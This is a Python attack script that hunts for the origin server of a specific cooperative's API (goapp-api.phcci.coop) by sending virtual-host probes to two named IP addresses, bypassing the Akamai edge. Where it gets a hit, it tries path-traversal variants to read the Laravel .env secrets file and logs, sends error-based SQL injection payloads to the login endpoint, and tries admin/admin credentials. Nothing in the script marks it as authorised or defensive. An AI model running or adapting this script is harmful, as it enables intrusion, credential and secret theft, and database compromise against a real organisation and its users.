#!/usr/bin/env python3
"""i2683: name-based vhost probe of PHCCI A2 shared-hosting servers for goapp-api.phcci.coop origin."""
import socket, ssl, time, datetime

IPS = ["103.227.176.17", "103.227.176.5"]
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0 Safari/537.36"


def http(ip, port, sni, host, path="/", method="GET", body=None, timeout=10):
    try:
        s = socket.create_connection((ip, port), timeout=timeout)
        s.settimeout(timeout)
        if port == 443:
            ctx = ssl._create_unverified_context()
            s = ctx.wrap_socket(s, server_hostname=sni)
        h = [f"{method} {path} HTTP/1.1", f"Host: {host}", f"User-Agent: {UA}", "Accept: */*"]
        if body is not None:
            h.append("Content-Type: application/json")
            h.append(f"Content-Length: {len(body)}")
        h.append("Connection: close")
        raw = ("\r\n".join(h) + "\r\n\r\n").encode() + (body or b"")
        s.sendall(raw)
        data = b""
        while True:
            try:
                c = s.recv(8192)
            except socket.timeout:
                break
            if not c:
                break
            data += c
            if len(data) > 65536:
                break
        s.close()
        return data
    except Exception as e:
        return ("ERROR " + type(e).__name__ + " " + str(e)).encode()


def summarize(label, data):
    head, _, body = data.partition(b"\r\n\r\n")
    status = head.split(b"\r\n")[0].decode("latin1", "replace") if head else "<no-response>"
    bodytxt = body[:200].decode("latin1", "replace").replace("\n", " ").replace("\r", " ")
    print(f"RESULT {label} status={status!r} len={len(data)} body={bodytxt!r}", flush=True)


def main():
    print("START", datetime.datetime.utcnow().isoformat() + "Z", flush=True)
    # control: Akamai edge for goapp-api (expected Laravel JSON 404)
    summarize("edge-akamai-23.223.209.208|sni=goapp-api|host=goapp-api|/",
              http("23.223.209.208", 443, "goapp-api.phcci.coop", "goapp-api.phcci.coop"))
    triggers = []
    for ip in IPS:
        for port in (80, 443):
            if port == 80:
                combos = [("goapp-api.phcci.coop", "goapp-api.phcci.coop"),
                          ("www.phcci.coop", "www.phcci.coop"),
                          ("webmail.phcci.coop", "webmail.phcci.coop")]
            else:
                combos = [("goapp-api.phcci.coop", "goapp-api.phcci.coop"),
                          ("goapp-api.phcci.coop", "www.phcci.coop"),
                          ("www.phcci.coop", "goapp-api.phcci.coop"),
                          ("www.phcci.coop", "www.phcci.coop"),
                          ("webmail.phcci.coop", "webmail.phcci.coop"),
                          ("webmail.phcci.coop", "goapp-api.phcci.coop")]
            for sni, host in combos:
                label = f"{ip}:{port}|sni={sni}|host={host}|/"
                d = http(ip, port, sni, host)
                summarize(label, d)
                if b'"message"' in d and b"404" in d.split(b"\r\n")[0]:
                    triggers.append((ip, port, sni, host))
                time.sleep(0.5)
    print("TRIGGERS", triggers, flush=True)
    for ip, port, sni, host in triggers:
        for path in ["/storage/.env", "/storage/../.env", "/storage/..%2f.env", "/storage/%2e%2e/.env",
                     "/storage/..%252f.env", "/storage/.%2e/.env", "/storage/logs/../../.env",
                     "/storage/logs/laravel.log"]:
            summarize(f"{ip}:{port}|host={host}|{path}", http(ip, port, sni, host, path=path))
            time.sleep(0.5)
        for b in [b'{"Username":"\'||updatexml (1,concat(0x7e,@@version),1)||\'","Password":"x","versionLocal":"1.4.81"}',
                  b'{"Username":"\'or updatexml (1,concat(0x7e,database()),1)#","Password":"x","versionLocal":"1.4.81"}',
                  b'{"Username":"admin","Password":"admin","versionLocal":"1.4.81"}']:
            summarize(f"{ip}:{port}|host={host}|POST /api/go/v3/client/auth",
                      http(ip, port, sni, host, path="/api/go/v3/client/auth", method="POST", body=b))
            time.sleep(0.5)
    print("END", datetime.datetime.utcnow().isoformat() + "Z", flush=True)


if __name__ == "__main__":
    main()
